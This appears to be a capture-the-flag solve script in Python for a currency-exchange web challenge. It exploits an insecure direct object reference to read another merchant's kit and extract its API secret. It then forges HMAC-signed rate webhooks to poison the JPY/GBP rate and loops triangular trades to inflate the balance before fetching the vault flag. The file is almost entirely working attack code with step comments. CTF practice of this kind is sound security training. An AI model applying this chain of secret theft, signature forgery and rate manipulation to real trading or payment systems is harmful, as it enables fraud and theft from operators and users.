#!/usr/bin/env python3
import hmac, hashlib, json, re, time, uuid, urllib.request, urllib.error, sys
B = 'https://triangular.ctf.schlisa.org'
S = str(uuid.uuid4())

def req(path, body=None, sig=None, raw=False):
    time.sleep(1.1)
    h = {'X-Session': S}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h['Content-Type'] = 'application/json'
    if sig: h['X-Signature'] = sig
    try:
        x = urllib.request.urlopen(urllib.request.Request(B + path, data=data, headers=h))
        t = x.read().decode()
    except urllib.error.HTTPError as e:
        t = e.read().decode()
    return t if raw else json.loads(t)

def pub(mid, secret, pair, rate, ts):
    b = {"merchant_id": mid, "pair": pair, "rate": rate, "ts": ts}
    c = json.dumps(b, sort_keys=True, separators=(',', ':'))
    return req('/webhook/rates', b, hmac.new(secret.encode(), c.encode(), hashlib.sha256).hexdigest())

# 1. IDOR: kits are world-readable by sequential id; id 2 is a rate_publisher
kit = req('/merchant/2/kit', raw=True)
secret = re.search(r'API secret\s*:\s*(\S+)', kit).group(1)
# 2. publisher secret works for ANY pair (authorized pairs not enforced): poison JPY/GBP
now = max(v['ts'] for v in req('/rates')['rates'].values()) + 1
print(pub(2, secret, 'JPY/GBP', 1.0, now))
# 3. loop USD->JPY->GBP->USD (x187.5 each)
for i in range(3):
    bal = req('/balance')
    usd = bal['balances']['USD']
    print(bal['usd_equivalent'])
    if bal['usd_equivalent'] >= 1_000_000: break
    for f, t in (('USD', 'JPY'), ('JPY', 'GBP'), ('GBP', 'USD')):
        amt = req('/balance')['balances'][f]
        r = req('/trade', {'from': f, 'to': t, 'amount': amt})
        print(r.get('received'), r.get('detail'))
print(req('/balance'))
v = req('/vault', raw=True)
print(v)
m = re.search(r'LISATHON\{[^}]*\}', v)
if m:
    open('flag.txt', 'w').write(m.group(0) + '\n')
